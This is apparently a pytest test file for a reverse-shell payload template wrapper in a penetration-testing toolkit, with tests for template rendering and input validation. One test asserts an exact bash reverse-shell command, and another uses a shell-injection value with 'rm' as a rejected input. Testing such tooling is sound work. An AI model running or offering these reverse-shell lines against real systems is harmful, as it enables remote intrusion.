import pytest

from pentk_core.proxy import ProxyConfig
from pentk_runner.tools.base import Finding
from pentk_runner.tools.revshell import RevshellArgs, RevshellWrapper


def test_build_command_returns_true_no_op():
    args = RevshellArgs(language="bash", lhost="10.0.0.5", lport=4444)
    cmd = RevshellWrapper().build_command(args, egress="direct", proxy=None)
    assert cmd == ["true"]


@pytest.mark.parametrize("lang", [
    "bash", "sh", "python", "php", "perl", "powershell", "ncat-mkfifo", "nc-e",
])
def test_all_eight_languages_render(lang):
    args = RevshellArgs(language=lang, lhost="10.0.0.5", lport=4444)
    findings = RevshellWrapper().parse_output("", "", _args=args)
    assert len(findings) == 1
    f = findings[0]
    assert f.kind == "payload_template"
    assert f.data["language"] == lang
    assert f.data["lhost"] == "10.0.0.5"
    assert f.data["lport"] == 4444
    assert "10.0.0.5" in f.data["payload"]
    assert "4444" in f.data["payload"]


def test_bash_template_exact():
    args = RevshellArgs(language="bash", lhost="10.0.0.5", lport=4444)
    findings = RevshellWrapper().parse_output("", "", _args=args)
    assert findings[0].data["payload"] == "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"


def test_python_template_exact():
    args = RevshellArgs(language="python", lhost="10.0.0.5", lport=4444)
    findings = RevshellWrapper().parse_output("", "", _args=args)
    payload = findings[0].data["payload"]
    assert payload.startswith("python3 -c '")
    assert "10.0.0.5" in payload
    assert "4444" in payload


def test_lhost_validation_rejects_public():
    with pytest.raises(ValueError):
        RevshellArgs(language="bash", lhost="8.8.8.8", lport=4444)


def test_lhost_validation_rejects_shell_meta():
    with pytest.raises(ValueError):
        RevshellArgs(language="bash", lhost="10.0.0.5; rm", lport=4444)


def test_lport_out_of_range_rejected():
    with pytest.raises(ValueError):
        RevshellArgs(language="bash", lhost="10.0.0.5", lport=0)
    with pytest.raises(ValueError):
        RevshellArgs(language="bash", lhost="10.0.0.5", lport=65536)


def test_unknown_language_rejected():
    with pytest.raises(ValueError):
        RevshellArgs(language="ruby", lhost="10.0.0.5", lport=4444)  # type: ignore[arg-type]


def test_parse_output_without_args_returns_empty():
    """parse_output called by the runner without _args (current ScanRunner)
    must not crash; it just produces no findings. The wrapper-aware
    runner extension (Task 5) will pass _args."""
    findings = RevshellWrapper().parse_output("", "")
    assert findings == []
